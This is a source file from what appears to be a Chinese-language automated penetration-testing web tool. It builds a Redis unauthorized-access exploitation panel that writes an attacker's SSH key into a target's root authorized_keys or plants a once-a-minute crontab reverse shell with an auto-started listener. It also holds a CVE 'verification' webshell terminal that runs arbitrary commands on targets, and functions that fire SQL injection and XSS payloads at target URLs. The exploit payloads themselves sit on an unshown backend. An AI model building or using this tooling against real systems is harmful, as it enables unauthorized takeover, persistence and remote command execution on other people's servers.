        <div style="background: linear-gradient(135deg, #f093fb 0%, #f5576c 100%); border-radius: 8px; padding: 20px; margin-bottom: 20px; color: white;">
          <h3 style="color: white; margin-bottom: 15px;">⚠️ Redis未授权访问 - 可以获取Shell</h3>
          <p style="margin-bottom: 10px;">Redis未授权访问是严重的安全漏洞，可以通过以下方法获取目标系统的Shell：</p>
          <ul style="margin: 0; padding-left: 20px;">
            <li>写入SSH公钥 - 最可靠的方法</li>
            <li>写入Crontab定时任务 - 反弹Shell</li>
            <li>主从复制RCE - 加载恶意模块</li>
          </ul>
        </div>

        <!-- 利用方法选择 -->
        <div style="display: grid; grid-template-columns: 1fr 1fr; gap: 15px; margin-bottom: 20px;">
          <!-- SSH公钥写入 -->
          <div style="background: rgba(59, 130, 246, 0.1); border-radius: 8px; padding: 20px; border: 2px solid transparent; cursor: pointer;" 
               onclick="selectExploitMethod('ssh')" 
               id="exploitMethodSSH">
            <div style="font-size: 32px; text-align: center; margin-bottom: 10px;">🔑</div>
            <h4 style="color: #3b82f6; text-align: center; margin-bottom: 10px;">SSH公钥写入</h4>
            <p style="color: #94a3b8; font-size: 12px; text-align: center;">
              写入SSH公钥到authorized_keys<br>
              最可靠的方法，直接SSH登录
            </p>
          </div>

          <!-- Crontab写入 -->
          <div style="background: rgba(168, 85, 247, 0.1); border-radius: 8px; padding: 20px; border: 2px solid transparent; cursor: pointer;" 
               onclick="selectExploitMethod('crontab')" 
               id="exploitMethodCrontab">
            <div style="font-size: 32px; text-align: center; margin-bottom: 10px;">⏰</div>
            <h4 style="color: #a855f7; text-align: center; margin-bottom: 10px;">Crontab定时任务</h4>
            <p style="color: #94a3b8; font-size: 12px; text-align: center;">
              写入定时任务反弹Shell<br>
              每分钟执行一次
            </p>
          </div>
        </div>

        <!-- SSH公钥利用表单 -->
        <div id="sshExploitForm" style="display: none;">
          <h4 style="color: white; margin-bottom: 15px;">🔑 SSH公钥写入</h4>
          <div style="margin-bottom: 15px;">
            <label style="color: #94a3b8; font-size: 12px; display: block; margin-bottom: 5px;">目标用户:</label>
            <select id="sshTargetUser" style="width: 100%; background: #0f172a; border: 1px solid #334155; color: white; padding: 10px; border-radius: 4px;">
              <option value="root">root (推荐)</option>
              <option value="ubuntu">ubuntu</option>
              <option value="admin">admin</option>
              <option value="user">user</option>
            </select>
          </div>
          <div style="margin-bottom: 15px;">
            <label style="color: #94a3b8; font-size: 12px; display: block; margin-bottom: 5px;">SSH公钥:</label>
            <textarea id="sshPublicKey" placeholder="粘贴你的SSH公钥 (ssh-rsa AAAA...)" style="width: 100%; height: 100px; background: #0f172a; border: 1px solid #334155; color: white; padding: 10px; border-radius: 4px; font-family: monospace; font-size: 12px;"></textarea>
            <div style="margin-top: 8px; font-size: 11px; color: #94a3b8;">
              💡 提示: 使用 <code style="background: rgba(0,0,0,0.3); padding: 2px 6px; border-radius: 3px;">ssh-keygen -t rsa</code> 生成密钥对，然后粘贴公钥内容
            </div>
          </div>
          <button class="btn btn-danger" onclick="exploitRedisSSH()" style="width: 100%;">
            🚀 执行SSH公钥写入
          </button>
        </div>

        <!-- Crontab利用表单 -->
        <div id="crontabExploitForm" style="display: none;">
          <h4 style="color: white; margin-bottom: 15px;">⏰ Crontab定时任务反弹Shell</h4>
          <div style="margin-bottom: 15px;">
            <label style="color: #94a3b8; font-size: 12px; display: block; margin-bottom: 5px;">你的IP地址:</label>
            <input type="text" id="reverseShellIP" placeholder="输入你的IP地址 (如: 192.168.1.100)" style="width: 100%; background: #0f172a; border: 1px solid #334155; color: white; padding: 10px; border-radius: 4px;" />
          </div>
          <div style="margin-bottom: 15px;">
            <label style="color: #94a3b8; font-size: 12px; display: block; margin-bottom: 5px;">监听端口:</label>
            <input type="number" id="reverseShellPort" value="4444" placeholder="4444" style="width: 100%; background: #0f172a; border: 1px solid #334155; color: white; padding: 10px; border-radius: 4px;" />
          </div>
          <div style="margin-bottom: 15px; padding: 12px; background: rgba(34, 197, 94, 0.1); border-radius: 4px; border-left: 3px solid #22c55e;">
            <div style="color: #22c55e; font-size: 12px; margin-bottom: 8px;">
              <strong>✅ 内置监听器 - 无需nc命令</strong>
            </div>
            <p style="color: #94a3b8; font-size: 11px; margin: 0;">
              系统会自动启动监听器，无需手动执行nc命令
            </p>
          </div>
          <button class="btn btn-danger" onclick="exploitRedisCrontab()" style="width: 100%;">
            🚀 执行Crontab写入并启动监听器
          </button>
        </div>

        <!-- 执行结果 -->
        <div id="redisExploitResult" style="display: none; margin-top: 20px;"></div>
      </div>
    </div>
  `;

  document.body.appendChild(modal);
}
window.openRedisExploitPanel = openRedisExploitPanel;

// 选择利用方法
function selectExploitMethod(method) {
  // 重置所有方法的边框
  document.getElementById('exploitMethodSSH').style.border = '2px solid transparent';
  document.getElementById('exploitMethodCrontab').style.border = '2px solid transparent';
  
  // 隐藏所有表单
  document.getElementById('sshExploitForm').style.display = 'none';
  document.getElementById('crontabExploitForm').style.display = 'none';
  document.getElementById('redisExploitResult').style.display = 'none';
  
  // 显示选中的方法
  if (method === 'ssh') {
    document.getElementById('exploitMethodSSH').style.border = '2px solid #3b82f6';
    document.getElementById('sshExploitForm').style.display = 'block';
  } else if (method === 'crontab') {
    document.getElementById('exploitMethodCrontab').style.border = '2px solid #a855f7';
    document.getElementById('crontabExploitForm').style.display = 'block';
    
    // 更新监听端口显示
    const portInput = document.getElementById('reverseShellPort');
    portInput.addEventListener('input', () => {
      document.getElementById('displayPort').textContent = portInput.value;
    });
  }
}
window.selectExploitMethod = selectExploitMethod;

// 执行SSH公钥写入
async function exploitRedisSSH() {
  const creds = window.lastAttackCredentials;
  const targetUser = document.getElementById('sshTargetUser').value;
  const publicKey = document.getElementById('sshPublicKey').value.trim();
  const resultDiv = document.getElementById('redisExploitResult');
  
  if (!publicKey) {
    alert('请输入SSH公钥');
    return;
  }
  
  resultDiv.style.display = 'block';
  resultDiv.innerHTML = '<div class="loading">🔄 正在写入SSH公钥...</div>';
  
  try {
    const response = await fetch(`${API_BASE}/api/redis-exploit/ssh-key`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        host: creds.host,
        port: creds.port,
        password: creds.password === '(无密码)' ? null : creds.password,
        ssh_public_key: publicKey,
        target_user: targetUser,
        timeout: 10
      })
    });
    
    const result = await response.json();
    
    if (result.success) {
      resultDiv.innerHTML = `
        <div style="background: linear-gradient(135deg, #10b981 0%, #059669 100%); border-radius: 8px; padding: 20px; color: white;">
          <h4 style="color: white; margin-bottom: 15px;">✅ SSH公钥写入成功！</h4>
          <div style="margin-bottom: 15px;">
            <strong>目标用户:</strong> ${result.target_user}<br>
            <strong>SSH命令:</strong> <code style="background: rgba(0,0,0,0.3); padding: 4px 8px; border-radius: 4px;">${result.ssh_command}</code>
          </div>
          <div style="background: rgba(0,0,0,0.2); border-radius: 4px; padding: 15px; margin-top: 15px;">
            <strong>下一步操作:</strong>
            <ol style="margin: 10px 0; padding-left: 20px;">
              ${result.steps.map(step => `<li style="margin-bottom: 5px;">${step}</li>`).join('')}
            </ol>
          </div>
          <div style="margin-top: 15px; padding: 12px; background: rgba(251, 191, 36, 0.2); border-radius: 4px;">
            <strong>💡 提示:</strong> ${result.note}
          </div>
        </div>
      `;
    } else {
      resultDiv.innerHTML = `
        <div style="background: rgba(239, 68, 68, 0.1); border-radius: 8px; padding: 20px; border-left: 4px solid #ef4444;">
          <h4 style="color: #ef4444; margin-bottom: 10px;">❌ SSH公钥写入失败</h4>
          <p style="color: #94a3b8;">${result.error}</p>
          ${result.note ? `<p style="color: #fbbf24; margin-top: 10px;">💡 ${result.note}</p>` : ''}
        </div>
      `;
    }
  } catch (error) {
    resultDiv.innerHTML = `<div class="error">❌ 执行失败: ${error.message}</div>`;
  }
}
window.exploitRedisSSH = exploitRedisSSH;

// 执行Crontab写入
async function exploitRedisCrontab() {
  const creds = window.lastAttackCredentials;
  const reverseIP = document.getElementById('reverseShellIP').value.trim();
  const reversePort = parseInt(document.getElementById('reverseShellPort').value);
  const resultDiv = document.getElementById('redisExploitResult');
  
  if (!reverseIP) {
    alert('请输入你的IP地址');
    return;
  }
  
  if (!reversePort || reversePort < 1 || reversePort > 65535) {
    alert('请输入有效的端口号 (1-65535)');
    return;
  }
  
  resultDiv.style.display = 'block';
  resultDiv.innerHTML = '<div class="loading">🔄 步骤1/3: 启动内置监听器...</div>';
  
  try {
    // 步骤1: 启动监听器
    const listenerResponse = await fetch(`${API_BASE}/api/redis-exploit/listener/start`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        port: reversePort
      })
    });
    
    const listenerResult = await listenerResponse.json();
    
    if (!listenerResult.success) {
      resultDiv.innerHTML = `
        <div style="background: rgba(239, 68, 68, 0.1); border-radius: 8px; padding: 20px; border-left: 4px solid #ef4444;">
          <h4 style="color: #ef4444; margin-bottom: 10px;">❌ 启动监听器失败</h4>
          <p style="color: #94a3b8;">${listenerResult.error}</p>
        </div>
      `;
      return;
    }
    
    // 步骤2: 写入Crontab
    resultDiv.innerHTML = '<div class="loading">🔄 步骤2/3: 写入Crontab定时任务...</div>';
    
    const response = await fetch(`${API_BASE}/api/redis-exploit/crontab`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        host: creds.host,
        port: creds.port,
        password: creds.password === '(无密码)' ? null : creds.password,
        reverse_shell_ip: reverseIP,
        reverse_shell_port: reversePort,
        timeout: 10
      })
    });
    
    const result = await response.json();
    
    if (result.success) {
      // 步骤3: 打开监听器界面
      resultDiv.innerHTML = '<div class="loading">🔄 步骤3/3: 打开监听器界面...</div>';
      
      setTimeout(() => {
        openReverseShellListener(reversePort, creds.host);
        
        resultDiv.innerHTML = `
          <div style="background: linear-gradient(135deg, #10b981 0%, #059669 100%); border-radius: 8px; padding: 20px; color: white;">
            <h4 style="color: white; margin-bottom: 15px;">✅ Crontab定时任务写入成功！</h4>
            <div style="margin-bottom: 15px;">
              <strong>反弹Shell地址:</strong> ${result.reverse_shell}<br>
              <strong>定时任务:</strong> <code style="background: rgba(0,0,0,0.3); padding: 4px 8px; border-radius: 4px; font-size: 11px;">${result.cron_job}</code>
            </div>
            <div style="background: rgba(0,0,0,0.2); border-radius: 4px; padding: 15px; margin-top: 15px;">
              <strong>✅ 监听器已启动:</strong>
              <ul style="margin: 10px 0; padding-left: 20px;">
                <li>监听端口: ${reversePort}</li>
                <li>等待连接中...</li>
                <li>定时任务每分钟执行一次</li>
                <li>监听器界面已打开</li>
              </ul>
            </div>
            <div style="margin-top: 15px; padding: 12px; background: rgba(59, 130, 246, 0.2); border-radius: 4px;">
              <strong>💡 提示:</strong> 等待1分钟，cron会自动执行任务并连接到监听器
            </div>
          </div>
        `;
      }, 500);
    } else {
      // 写入失败，停止监听器
      await fetch(`${API_BASE}/api/redis-exploit/listener/stop`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ port: reversePort })
      });
      
      resultDiv.innerHTML = `
        <div style="background: rgba(239, 68, 68, 0.1); border-radius: 8px; padding: 20px; border-left: 4px solid #ef4444;">
          <h4 style="color: #ef4444; margin-bottom: 10px;">❌ Crontab写入失败</h4>
          <p style="color: #94a3b8;">${result.error}</p>
          ${result.note ? `<p style="color: #fbbf24; margin-top: 10px;">💡 ${result.note}</p>` : ''}
        </div>
      `;
    }
  } catch (error) {
    resultDiv.innerHTML = `<div class="error">❌ 执行失败: ${error.message}</div>`;
  }
}
window.exploitRedisCrontab = exploitRedisCrontab;

// Initialize on load
init();

// ============ Vision Mode Functions ============

function updateLiveScreenshot(data) {
  if (!elements.liveViewPanel) return;

  elements.liveViewPanel.style.display = 'block';

  if (data.screenshot && elements.liveScreenshot) {
    elements.liveScreenshot.src = `data:image/png;base64,${data.screenshot}`;
    elements.liveScreenshot.style.display = 'block';
  }

  if (data.url && elements.liveUrl) {
    elements.liveUrl.textContent = data.url;
    elements.liveUrl.title = data.url;
  }

  if (elements.liveAction) {
    elements.liveAction.textContent = `正在分析: ${data.title || data.url}`;
  }

  // Clear previous overlays
  if (elements.elementOverlay) {
    elements.elementOverlay.innerHTML = '';
  }
}

function updateDetectedElements(data) {
  if (!elements.elementsItems) return;

  const elementsData = data.elements || [];

  // Update elements list
  if (elementsData.length === 0) {
    elements.elementsItems.innerHTML = '<div class="no-elements">未检测到可点击元素</div>';
  } else {
    elements.elementsItems.innerHTML = elementsData.map((el, i) => `
      <div class="element-item" data-index="${i}">
        <span class="element-type ${el.element_type || el.type}">${getElementTypeName(el.element_type || el.type)}</span>
        <span class="element-desc">${escapeHtml(el.description || el.text || '未知')}</span>
      </div>
    `).join('');
  }

  // Draw element overlays on screenshot
  if (elements.elementOverlay && elements.liveScreenshot) {
    const img = elements.liveScreenshot;
    const scaleX = img.clientWidth / 1920;
    const scaleY = img.clientHeight / 1080;

    elements.elementOverlay.innerHTML = elementsData.map((el, i) => {
      const x = (el.x - el.width / 2) * scaleX;
      const y = (el.y - el.height / 2) * scaleY;
      const w = el.width * scaleX;
      const h = el.height * scaleY;
      return `<div class="element-box" style="left:${x}px;top:${y}px;width:${w}px;height:${h}px;" title="${escapeHtml(el.description || '')}"></div>`;
    }).join('');
  }

  if (elements.liveAction) {
    elements.liveAction.textContent = `检测到 ${elementsData.length} 个可点击元素`;
  }

  addLog('info', `视觉分析: 检测到 ${elementsData.length} 个可点击元素`);
}

function showClickStart(data) {
  const element = data.element || {};

  if (elements.liveAction) {
    elements.liveAction.textContent = `准备点击: ${element.description || element.text || '未知元素'}`;
  }

  // Show click indicator
  if (elements.clickIndicator && elements.liveScreenshot) {
    const img = elements.liveScreenshot;
    const scaleX = img.clientWidth / 1920;
    const scaleY = img.clientHeight / 1080;

    const x = element.x * scaleX;
    const y = element.y * scaleY;

    elements.clickIndicator.style.left = `${x}px`;
    elements.clickIndicator.style.top = `${y}px`;
    elements.clickIndicator.classList.add('active');

    // Animate click
    setTimeout(() => {
      elements.clickIndicator.classList.add('clicking');
    }, 100);
  }

  addLog('info', `🖱️ 准备点击: ${element.description || element.text || '未知元素'} (${element.x}, ${element.y})`);
}

function showClickComplete(data) {
  const element = data.element || {};

  // Hide click indicator
  if (elements.clickIndicator) {
    elements.clickIndicator.classList.remove('active', 'clicking');
  }

  if (data.success) {
    if (data.url_changed) {
      if (elements.liveAction) {
        elements.liveAction.textContent = `点击成功! 跳转到新页面`;
      }
      addLog('success', `✅ 点击成功: ${element.description || ''} → ${data.after_url}`);
    } else {
      if (elements.liveAction) {
        elements.liveAction.textContent = `点击完成，页面未变化`;
      }
      addLog('info', `✅ 点击完成: ${element.description || ''}`);
    }

    // Update screenshot
    if (data.screenshot && elements.liveScreenshot) {
      elements.liveScreenshot.src = `data:image/png;base64,${data.screenshot}`;
    }
  } else {
    if (elements.liveAction) {
      elements.liveAction.textContent = `点击失败: ${data.error || '未知错误'}`;
    }
    addLog('warning', `❌ 点击失败: ${element.description || ''} - ${data.error || ''}`);
  }
}

function getElementTypeName(type) {
  const typeNames = {
    'button': '按钮',
    'link': '链接',
    'input': '输入',
    'menu': '菜单',
    'icon': '图标',
    'card': '卡片',
    'tab': '标签',
    'unknown': '未知'
  };
  return typeNames[type] || type || '未知';
}


// ============ Tech Stack Functions ============

function updateTechStack(tech) {
  if (!tech || Object.keys(tech).length === 0) return;

  detectedTechStack = tech;

  if (elements.techStackPanel) {
    elements.techStackPanel.style.display = 'block';
  }

  if (elements.techStackContent) {
    elements.techStackContent.innerHTML = renderTechStack(tech);
  }
}

function renderTechStack(tech) {
  let html = '<div class="tech-stack-grid">';

  // 服务器
  if (tech.server) {
    html += `
      <div class="tech-item">
        <span class="tech-icon">🖥️</span>
        <span class="tech-label">服务器</span>
        <span class="tech-value">${escapeHtml(tech.server.name)}${tech.server.version ? ' ' + tech.server.version : ''}</span>
      </div>
    `;
  }

  // 后端语言
  if (tech.language) {
    html += `
      <div class="tech-item">
        <span class="tech-icon">💻</span>
        <span class="tech-label">后端语言</span>
        <span class="tech-value">${escapeHtml(tech.language)}${tech.language_version ? ' ' + tech.language_version : ''}</span>
      </div>
    `;
  }

  // 框架
  if (tech.frameworks && tech.frameworks.length > 0) {
    const fwList = tech.frameworks.map(f => f.name + (f.version ? ' ' + f.version : '')).join(', ');
    html += `
      <div class="tech-item">
        <span class="tech-icon">🔧</span>
        <span class="tech-label">框架</span>
        <span class="tech-value">${escapeHtml(fwList)}</span>
      </div>
    `;
  }

  // 前端框架
  if (tech.frontend && tech.frontend.length > 0) {
    const feList = tech.frontend.map(f => f.name + (f.version ? ' ' + f.version : '')).join(', ');
    html += `
      <div class="tech-item">
        <span class="tech-icon">🎨</span>
        <span class="tech-label">前端</span>
        <span class="tech-value">${escapeHtml(feList)}</span>
      </div>
    `;
  }

  // CMS
  if (tech.cms) {
    html += `
      <div class="tech-item">
        <span class="tech-icon">📝</span>
        <span class="tech-label">CMS</span>
        <span class="tech-value">${escapeHtml(tech.cms.name)}${tech.cms.version ? ' ' + tech.cms.version : ''}</span>
      </div>
    `;
  }

  // WAF
  if (tech.waf) {
    html += `
      <div class="tech-item waf">
        <span class="tech-icon">🛡️</span>
        <span class="tech-label">WAF</span>
        <span class="tech-value">${escapeHtml(tech.waf)}</span>
      </div>
    `;
  }

  // CDN
  if (tech.cdn) {
    html += `
      <div class="tech-item">
        <span class="tech-icon">🌐</span>
        <span class="tech-label">CDN</span>
        <span class="tech-value">${escapeHtml(tech.cdn)}</span>
      </div>
    `;
  }

  // 原始响应头
  if (tech.raw_headers && Object.keys(tech.raw_headers).length > 0) {
    const headersHtml = Object.entries(tech.raw_headers)
      .map(([k, v]) => `<code>${escapeHtml(k)}: ${escapeHtml(v)}</code>`)
      .join('<br>');
    html += `
      <div class="tech-item tech-headers">
        <span class="tech-icon">📋</span>
        <span class="tech-label">响应头</span>
        <span class="tech-value">${headersHtml}</span>
      </div>
    `;
  }

  html += '</div>';
  return html;
}

function clearTechStack() {
  detectedTechStack = {};
  if (elements.techStackPanel) {
    elements.techStackPanel.style.display = 'none';
  }
  if (elements.techStackContent) {
    elements.techStackContent.innerHTML = '';
  }
}


// ============ CVE无害化验证功能 ============

// CVE验证函数
async function verifyCVE(vulnIndex, command) {
  const vuln = vulnerabilities[vulnIndex];
  if (!vuln || !vuln.cve_id) {
    addLog('error', 'CVE信息不完整');
    return;
  }

  // 初始化webshell终端（如果还没有）
  const containerId = `cveWebshell${vulnIndex}`;
  const container = document.getElementById(containerId);
  if (!container) {
    addLog('error', 'Webshell容器未找到');
    return;
  }

  // 创建webshell终端
  if (!container.querySelector('.webshell-terminal')) {
    container.innerHTML = `
      <div class="webshell-terminal">
        <div class="webshell-header">
          <span class="webshell-title">🖥️ CVE验证终端 - ${vuln.cve_id}</span>
          <div class="webshell-controls">
            <button class="webshell-btn" onclick="clearWebshell('${containerId}')">清屏</button>
            <button class="webshell-btn" onclick="copyWebshell('${containerId}')">复制</button>
          </div>
        </div>
        <div class="webshell-output" id="${containerId}Output"></div>
      </div>
    `;
  }

  const output = document.getElementById(`${containerId}Output`);

  // 添加命令提示符
  const promptDiv = document.createElement('div');
  promptDiv.className = 'webshell-entry';
  promptDiv.innerHTML = `
    <div class="webshell-prompt">
      <span class="webshell-user">root@scanner</span>:<span class="webshell-path">~</span>$ ${escapeHtml(command)}
      <span class="webshell-cve-tag">${vuln.cve_id}</span>
    </div>
  `;
  output.appendChild(promptDiv);

  // 添加加载状态
  const loadingDiv = document.createElement('div');
  loadingDiv.className = 'webshell-loading';
  loadingDiv.innerHTML = `
    <span class="webshell-spinner"></span>
    <span>正在验证 ${vuln.cve_id}...</span>
  `;
  output.appendChild(loadingDiv);
  output.scrollTop = output.scrollHeight;

  try {
    // 发送CVE验证请求
    const response = await fetch(`${API_BASE}/api/cve/verify`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        cve_id: vuln.cve_id,
        target_url: vuln.location,
        command: command
      })
    });

    const result = await response.json();

    // 移除加载状态
    loadingDiv.remove();

    // 显示结果
    const resultDiv = document.createElement('div');
    resultDiv.className = 'webshell-result-box';

    // 状态行
    const statusIcon = result.vulnerable ? '✅' : (result.error ? '❌' : '⚠️');
    const statusText = result.vulnerable ? '执行成功' : (result.error ? '执行失败' : '无法确认');
    const statusClass = result.vulnerable ? 'success' : (result.error ? 'error' : 'warning');

    resultDiv.innerHTML = `
      <div class="webshell-status-line">
        <span class="webshell-status ${statusClass}">${statusIcon} ${statusText}</span>
        <span class="webshell-time">⏱️ ${result.execution_time.toFixed(2)}s</span>
        <span class="webshell-exit-code">退出码: ${result.exit_code}</span>
        <span class="webshell-confidence">可信度: ${getConfidenceBadge(result.confidence)}</span>
      </div>
      ${result.output ? `<pre class="webshell-output-text">${escapeHtml(result.output)}</pre>` : ''}
      ${result.error ? `<div class="webshell-error-text">错误: ${escapeHtml(result.error)}</div>` : ''}
      ${result.evidence ? `<div class="webshell-evidence"><strong>证据:</strong> ${escapeHtml(result.evidence)}</div>` : ''}
      ${result.raw_response ? `
        <details class="webshell-raw-response">
          <summary>查看原始响应</summary>
          <pre>${escapeHtml(result.raw_response)}</pre>
        </details>
      ` : ''}
    `;

    output.appendChild(resultDiv);
    output.scrollTop = output.scrollHeight;

    // 记录日志
    addLog(result.vulnerable ? 'success' : 'warning',
      `CVE验证: ${vuln.cve_id} - ${command} - ${result.vulnerable ? '漏洞确认' : '未确认'}`);

  } catch (error) {
    loadingDiv.remove();

    const errorDiv = document.createElement('div');
    errorDiv.className = 'webshell-error-text';
    errorDiv.textContent = `错误: ${error.message}`;
    output.appendChild(errorDiv);
    output.scrollTop = output.scrollHeight;

    addLog('error', `CVE验证失败: ${error.message}`);
  }
}
window.verifyCVE = verifyCVE;

// 清屏函数
function clearWebshell(containerId) {
  const output = document.getElementById(`${containerId}Output`);
  if (output) {
    output.innerHTML = '';
    const infoDiv = document.createElement('div');
    infoDiv.className = 'webshell-result info';
    infoDiv.textContent = '终端已清空';
    output.appendChild(infoDiv);
  }
}
window.clearWebshell = clearWebshell;

// 复制函数
function copyWebshell(containerId) {
  const output = document.getElementById(`${containerId}Output`);
  if (output) {
    const text = output.innerText;
    navigator.clipboard.writeText(text).then(() => {
      const infoDiv = document.createElement('div');
      infoDiv.className = 'webshell-result info';
      infoDiv.textContent = '已复制到剪贴板';
      output.appendChild(infoDiv);
      setTimeout(() => infoDiv.remove(), 2000);
    });
  }
}
window.copyWebshell = copyWebshell;

// 可信度徽章
function getConfidenceBadge(confidence) {
  const badges = {
    'high': '<span class="confidence-badge high">高</span>',
    'medium': '<span class="confidence-badge medium">中</span>',
    'low': '<span class="confidence-badge low">低</span>'
  };
  return badges[confidence] || badges['low'];
}

// Copy to clipboard utility function
function copyToClipboard(text) {
  // Decode HTML entities
  const textarea = document.createElement('textarea');
  textarea.innerHTML = text;
  const decodedText = textarea.value;

  navigator.clipboard.writeText(decodedText).then(() => {
    // Show success message
    const toast = document.createElement('div');
    toast.style.cssText = `
      position: fixed;
      top: 20px;
      right: 20px;
      background: #10b981;
      color: white;
      padding: 12px 20px;
      border-radius: 8px;
      box-shadow: 0 4px 6px rgba(0,0,0,0.1);
      z-index: 10000;
      animation: slideIn 0.3s ease-out;
    `;
    toast.textContent = '✅ 已复制到剪贴板';
    document.body.appendChild(toast);

    setTimeout(() => {
      toast.style.animation = 'slideOut 0.3s ease-out';
      setTimeout(() => toast.remove(), 300);
    }, 2000);
  }).catch(err => {
    console.error('复制失败:', err);
    alert('复制失败，请手动复制');
  });
}
window.copyToClipboard = copyToClipboard;


// Vulnerability filtering
function filterVulnerabilities() {
  const severityFilter = document.getElementById('severityFilter')?.value || 'all';
  const typeFilter = document.getElementById('typeFilter')?.value || 'all';
  const searchFilter = document.getElementById('searchFilter')?.value.toLowerCase() || '';

  const vulnItems = document.querySelectorAll('.vuln-item');
  let visibleCount = 0;

  vulnItems.forEach((item) => {
    const vulnIndex = parseInt(item.dataset.vulnIndex);
    const vuln = vulnerabilities[vulnIndex];
    if (!vuln) return;

    // Check severity filter
    const severityMatch = severityFilter === 'all' || vuln.severity === severityFilter;

    // Check type filter
    const typeMatch = typeFilter === 'all' || vuln.vulnType === typeFilter;

    // Check search filter
    const searchMatch = !searchFilter ||
      vuln.location.toLowerCase().includes(searchFilter) ||
      (vuln.description && vuln.description.toLowerCase().includes(searchFilter)) ||
      (vuln.vulnType && vuln.vulnType.toLowerCase().includes(searchFilter));

    // Show or hide item
    if (severityMatch && typeMatch && searchMatch) {
      item.classList.remove('hidden');
      visibleCount++;
    } else {
      item.classList.add('hidden');
    }
  });

  // Update empty state
  const vulnList = document.getElementById('vulnList');
  const emptyState = vulnList.querySelector('.empty-state');

  if (visibleCount === 0 && vulnerabilities.length > 0) {
    if (!emptyState) {
      const newEmptyState = document.createElement('div');
      newEmptyState.className = 'empty-state';
      newEmptyState.textContent = '没有符合筛选条件的漏洞';
      vulnList.appendChild(newEmptyState);
    } else {
      emptyState.textContent = '没有符合筛选条件的漏洞';
      emptyState.style.display = 'block';
    }
  } else if (emptyState) {
    emptyState.style.display = 'none';
  }
}
window.filterVulnerabilities = filterVulnerabilities;

// Clear all filters
function clearFilters() {
  const severityFilter = document.getElementById('severityFilter');
  const typeFilter = document.getElementById('typeFilter');
  const searchFilter = document.getElementById('searchFilter');

  if (severityFilter) severityFilter.value = 'all';
  if (typeFilter) typeFilter.value = 'all';
  if (searchFilter) searchFilter.value = '';

  filterVulnerabilities();
}
window.clearFilters = clearFilters;


// Test individual payload
async function testPayload(vulnIndex, payloadIndex, payload) {
  const vuln = vulnerabilities[vulnIndex];
  if (!vuln) return;

  const resultDiv = document.getElementById(`payloadTestResult${vulnIndex}_${payloadIndex}`);
  if (!resultDiv) return;

  // Show loading
  resultDiv.style.display = 'block';
  resultDiv.innerHTML = '<span style="color: #fbbf24;">⏳ 测试中...</span>';

  try {
    // Decode HTML entities
    const textarea = document.createElement('textarea');
    textarea.innerHTML = payload;
    const decodedPayload = textarea.value;

    // Build test URL
    let testUrl = vuln.location;

    // For SQL injection, append payload to URL
    if (vuln.vulnType === 'sqli' || vuln.vulnType === 'xss') {
      // Extract parameter name from location
      const urlObj = new URL(vuln.location);
      const params = new URLSearchParams(urlObj.search);
      const paramName = Array.from(params.keys())[0] || 'id';

      // Replace parameter value with payload
      params.set(paramName, decodedPayload);
      testUrl = `${urlObj.origin}${urlObj.pathname}?${params.toString()}`;
    }

    // Send test request
    const response = await fetch(testUrl, {
      method: 'GET',
      mode: 'no-cors', // Avoid CORS issues
    });

    // Since we use no-cors, we can't read the response
    // But we can check if the request was sent
    resultDiv.innerHTML = `
      <div style="color: #10b981;">
        ✅ Payload已发送
      </div>
      <div style="font-size: 11px; margin-top: 4px; opacity: 0.8;">
        测试URL: ${escapeHtml(testUrl.substring(0, 100))}${testUrl.length > 100 ? '...' : ''}
      </div>
      <div style="font-size: 11px; margin-top: 4px; opacity: 0.8;">
        💡 由于浏览器CORS限制，无法读取响应。请在浏览器开发者工具的Network标签中查看实际响应。
      </div>
    `;

    addLog('info', `测试Payload: ${vuln.vulnType} - ${decodedPayload.substring(0, 50)}...`);

  } catch (error) {
    resultDiv.innerHTML = `
      <div style="color: #ef4444;">
        ❌ 测试失败: ${escapeHtml(error.message)}
      </div>
    `;
    addLog('error', `Payload测试失败: ${error.message}`);
  }
}
window.testPayload = testPayload;

// Test payload with backend proxy (better approach)
async function testPayloadWithProxy(vulnIndex, payloadIndex, payload) {
  const vuln = vulnerabilities[vulnIndex];
  if (!vuln) return;

  const resultDiv = document.getElementById(`payloadTestResult${vulnIndex}_${payloadIndex}`);
  if (!resultDiv) return;

  // Show loading
  resultDiv.style.display = 'block';
  resultDiv.innerHTML = '<span style="color: #fbbf24;">⏳ 测试中...</span>';

  try {
    // Decode HTML entities
    const textarea = document.createElement('textarea');
    textarea.innerHTML = payload;
    const decodedPayload = textarea.value;

    // Call backend API to test payload
    const response = await fetch('/api/test/payload', {
      method: 'POST',
      headers: {
        'Content-Type': 'application/json'
      },
      body: JSON.stringify({
        vuln_id: vuln.id,
        location: vuln.location,
        vuln_type: vuln.vulnType,
        payload: decodedPayload
      })
    });

    const result = await response.json();

    if (result.success) {
      resultDiv.innerHTML = `
        <div style="color: #10b981;">
          ✅ ${result.verified ? '验证成功！' : 'Payload已发送'}
        </div>
        ${result.response_length ? `
        <div style="font-size: 11px; margin-top: 4px;">
          响应长度: ${result.response_length} bytes
        </div>
        ` : ''}
        ${result.response_snippet ? `
        <div style="font-size: 11px; margin-top: 4px; max-height: 100px; overflow-y: auto; background: rgba(0,0,0,0.3); padding: 4px; border-radius: 4px;">
          <pre style="margin: 0; white-space: pre-wrap;">${escapeHtml(result.response_snippet)}</pre>
        </div>
        ` : ''}
        ${result.evidence && result.evidence.length > 0 ? `
        <div style="font-size: 11px; margin-top: 4px;">
          证据: ${result.evidence.join(', ')}
        </div>
        ` : ''}
      `;

      if (result.verified) {
        addLog('success', `Payload验证成功: ${vuln.vulnType}`);
      } else {
        addLog('info', `Payload已测试: ${vuln.vulnType}`);
      }
    } else {
      resultDiv.innerHTML = `
        <div style="color: #ef4444;">
          ❌ ${result.message || '测试失败'}
        </div>
      `;
      addLog('warning', `Payload测试失败: ${result.message}`);
    }

  } catch (error) {
    resultDiv.innerHTML = `
      <div style="color: #ef4444;">
        ❌ 测试失败: ${escapeHtml(error.message)}
      </div>
    `;
    addLog('error', `Payload测试错误: ${error.message}`);
  }
}
window.testPayloadWithProxy = testPayloadWithProxy;


// ========================================
// 主机扫描模式功能
// ========================================

// 主机扫描状态
let hostScanState = {
  isScanning: false,
  currentScanId: null,
  currentTarget: null,
  ws: null
};

// 主机扫描DOM元素
